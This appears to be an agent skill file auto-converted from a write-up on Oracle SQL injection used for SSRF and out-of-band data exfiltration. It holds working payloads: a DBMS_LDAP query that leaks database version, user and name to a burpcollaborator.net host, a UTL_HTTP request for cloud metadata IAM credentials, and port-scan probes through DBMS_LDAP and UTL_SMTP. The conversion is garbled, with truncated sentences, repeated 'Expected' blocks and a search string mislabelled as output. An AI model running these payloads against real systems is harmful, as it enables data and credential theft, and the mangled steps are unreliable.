---
id: challenge-oracle-injection-74f7c9
name: Oracle injection
description: Using Oracle to do Out of Band HTTP and DNS requests is well documented but as a means of exfiltrating SQL data in injections. We can always modify these techniques/functions to do other SSRF/XSPA. Installing Oracle can be really painful, especially if you want to set up a quick instance to try out commands. My friend and colleague at Appsecco, Abhisek Datta, pointed me to https://github.com/MaksymBilenko/docker-oracle-12c that allowed me to setup an instance on a t2.large AWS Ubuntu machine and Docker. I ran the docker command with the --network="host" flag so that I could mimic Oracle as an 
category: web
triggers: [oracle injection, sql_injection, unknown, oracle, injection]
tools: [nmap, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-943ee8d9d87b
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Oracle injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-943ee8d9d87b.json` (`TECH-666696FCF2AA9C34`)
**Source validation:** `imported`

## When to use

- Oracle injection
- sql_injection
- Unknown

## Steps

### 1. SSRF

Using Oracle to do Out of Band HTTP and DNS requests is well documented but as a means of exfiltrating SQL data in injections. We can always modify these techniques/functions to do other SSRF/XSPA. Installing Oracle can be really painful, especially if you want to set up a quick instance to try out commands. My friend and colleague at Appsecco, Abhisek Datta, pointed me to https://github.com/MaksymBilenko/docker-oracle-12c that allowed me to setup an instance on a t2.large AWS Ubuntu machine and

```bash
docker run -d --network="host" quay.io/maksymbilenko/oracle-12c
```

### 2. Oracle packages that support a URL or a Hostname/Port Number specification

In order to find any packages and functions that support a host and port specification, I ran a Google search on the Oracle Database Online Documentation. Specifically, The search returned the following results (not all can be used to perform outbound network) DBMS\_NETWORK\_ACL\_ADMIN UTL\_SMTP DBMS\_XDB DBMS\_SCHEDULER DBMS\_XDB\_CONFIG DBMS\_AQ UTL\_MAIL DBMS\_AQELM DBMS\_NETWORK\_ACL\_UTILITY DBMS\_MGD\_ID\_UTL UTL\_TCP DBMS\_MGWADM DBMS\_STREAMS\_ADM UTL\_HTTP This crude search obviously sk Documented artifact: SELECT DBMS_LDAP.INIT('scanme.nmap.org',22) FROM dual; SELECT DBMS_LDAP.INIT('scanme.nmap.org',25) FROM dual; SELECT DBMS_LDAP.INIT('scanme.nmap.org',80) FROM dual; SELECT DBMS_LDAP.INIT('scanme.nmap.org',8080) FROM dual;

**Expected:** site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum" ... SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(select name from V$database)||'.'||'d4iqio0n80d5j4yg7mpu6oeif9l09p.burpcollaborator.net',80) FROM dual; ... select UTL_HTTP.request('http://{target_ip}/latest/meta-data/iam/security-credentials/adminrole') from dual; ... select UTL_HTTP.request('http://scanme.nmap.org:22') from dual; select UTL_HTTP.request('http://sca

### 3. Oracle packages that support a URL or a Hostname/Port Number specification (command 2)

In order to find any packages and functions that support a host and port specification, I ran a Google search on the Oracle Database Online Documentation. Specifically, The search returned the following results (not all can be used to perform outbound network) DBMS\_NETWORK\_ACL\_ADMIN UTL\_SMTP DBMS\_XDB DBMS\_SCHEDULER DBMS\_XDB\_CONFIG DBMS\_AQ UTL\_MAIL DBMS\_AQELM DBMS\_NETWORK\_ACL\_UTILITY DBMS\_MGD\_ID\_UTL UTL\_TCP DBMS\_MGWADM DBMS\_STREAMS\_ADM UTL\_HTTP This crude search obviously sk Documented artifact: DECLARE c utl_smtp.connection; BEGIN c := UTL_SMTP.OPEN_CONNECTION('scanme.nmap.org',80,2); END;

**Expected:** site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum" ... SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(select name from V$database)||'.'||'d4iqio0n80d5j4yg7mpu6oeif9l09p.burpcollaborator.net',80) FROM dual; ... select UTL_HTTP.request('http://{target_ip}/latest/meta-data/iam/security-credentials/adminrole') from dual; ... select UTL_HTTP.request('http://scanme.nmap.org:22') from dual; select UTL_HTTP.request('http://sca

### 4. Oracle packages that support a URL or a Hostname/Port Number specification (command 3)

In order to find any packages and functions that support a host and port specification, I ran a Google search on the Oracle Database Online Documentation. Specifically, The search returned the following results (not all can be used to perform outbound network) DBMS\_NETWORK\_ACL\_ADMIN UTL\_SMTP DBMS\_XDB DBMS\_SCHEDULER DBMS\_XDB\_CONFIG DBMS\_AQ UTL\_MAIL DBMS\_AQELM DBMS\_NETWORK\_ACL\_UTILITY DBMS\_MGD\_ID\_UTL UTL\_TCP DBMS\_MGWADM DBMS\_STREAMS\_ADM UTL\_HTTP This crude search obviously sk Documented artifact: DECLARE c utl_smtp.connection; BEGIN c := UTL_SMTP.OPEN_CONNECTION('scanme.nmap.org',8080,2); END;

**Expected:** site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum" ... SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(select name from V$database)||'.'||'d4iqio0n80d5j4yg7mpu6oeif9l09p.burpcollaborator.net',80) FROM dual; ... select UTL_HTTP.request('http://{target_ip}/latest/meta-data/iam/security-credentials/adminrole') from dual; ... select UTL_HTTP.request('http://scanme.nmap.org:22') from dual; select UTL_HTTP.request('http://sca

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
